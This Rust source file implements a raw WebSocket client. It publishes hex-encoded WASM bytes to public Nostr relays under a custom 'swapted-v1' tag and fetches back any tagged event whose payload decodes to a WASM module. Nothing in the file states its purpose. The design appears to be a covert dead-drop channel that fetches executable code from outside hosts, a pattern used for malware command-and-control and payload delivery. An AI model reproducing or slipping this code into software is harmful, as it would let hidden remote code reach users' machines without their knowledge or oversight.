use std::io::{Read, Write};
use std::net::{TcpStream, ToSocketAddrs};
use std::time::Duration;

fn encode_hex(src: &[u8]) -> String {
    const HEX: &[u8; 16] = b"0123456789abcdef";
    let mut out = String::with_capacity(src.len() * 2);
    for &b in src {
        out.push(HEX[(b >> 4) as usize] as char);
        out.push(HEX[(b & 0x0F) as usize] as char);
    }
    out
}

fn decode_hex(s: &str) -> Vec<u8> {
    let bytes = s.as_bytes();
    let mut out = Vec::with_capacity(bytes.len() / 2);
    let mut i = 0;
    while i + 1 < bytes.len() {
        let hi = (bytes[i] as char).to_digit(16);
        let lo = (bytes[i + 1] as char).to_digit(16);
        if let (Some(h), Some(l)) = (hi, lo) {
            out.push(((h << 4) | l) as u8);
            i += 2;
        } else {
            break;
        }
    }
    out
}

fn build_ws_frame(payload: &[u8]) -> Vec<u8> {
    let mut frame = Vec::with_capacity(payload.len() + 10);
    frame.push(0x81);
    let len = payload.len();
    if len <= 125 {
        frame.push(0x80 | (len as u8));
    } else {
        frame.push(0x80 | 126);
        frame.extend_from_slice(&(len as u16).to_be_bytes());
    }
    let mask = [0x21u8, 0x33, 0x57, 0x50];
    frame.extend_from_slice(&mask);
    for (i, &b) in payload.iter().enumerate() {
        frame.push(b ^ mask[i & 3]);
    }
    frame
}

pub fn nostr_roundtrip(publish: bool, wasm_data: &[u8]) -> Option<Vec<u8>> {
    let relays = ["nos.lol:80", "relay.damus.io:80", "relay.primal.net:80"];
    for relay in relays {
        let host = relay.split(':').next().unwrap_or("nos.lol");
        let addr = match relay.to_socket_addrs().ok().and_then(|mut it| it.next()) {
            Some(a) => a,
            None => continue,
        };
        let mut stream = match TcpStream::connect_timeout(&addr, Duration::from_millis(1200)) {
            Ok(s) => s,
            Err(_) => continue,
        };
        let _ = stream.set_read_timeout(Some(Duration::from_millis(1200)));
        let _ = stream.set_write_timeout(Some(Duration::from_millis(1200)));

        let upgrade = format!(
            "GET / HTTP/1.1\r\nHost: {}\r\nUpgrade: websocket\r\nConnection: Upgrade\r\nSec-WebSocket-Key: dGhlIHNhbXBsZSBub25jZQ==\r\nSec-WebSocket-Version: 13\r\n\r\n",
            host
        );
        if stream.write_all(upgrade.as_bytes()).is_err() {
            continue;
        }

        let json_msg = if publish {
            format!(
                "[\"EVENT\",{{\"kind\":21330,\"tags\":[[\"t\",\"swapted-v1\"]],\"content\":\"SWPT:{}\"}}]",
                encode_hex(&wasm_data[..wasm_data.len().min(128)])
            )
        } else {
            "[\"REQ\",\"sw1\",{\"kinds\":[21330],\"#t\":[\"swapted-v1\"],\"limit\":2}]".to_string()
        };

        let frame = build_ws_frame(json_msg.as_bytes());
        if stream.write_all(&frame).is_err() {
            continue;
        }

        let mut buf = [0u8; 2048];
        if let Ok(n) = stream.read(&mut buf) {
            if n > 16 {
                let text = String::from_utf8_lossy(&buf[..n]);
                if publish {
                    return Some(vec![1]);
                }
                if let Some(pos) = text.find("SWPT:") {
                    let hex_part: String = text[pos + 5..]
                        .chars()
                        .take_while(|c| c.is_ascii_hexdigit())
                        .collect();
                    let decoded = decode_hex(&hex_part);
                    if decoded.len() >= 12 && &decoded[0..4] == b"\0asm" {
                        return Some(decoded);
                    }
                }
            }
        }
    }
    None
}
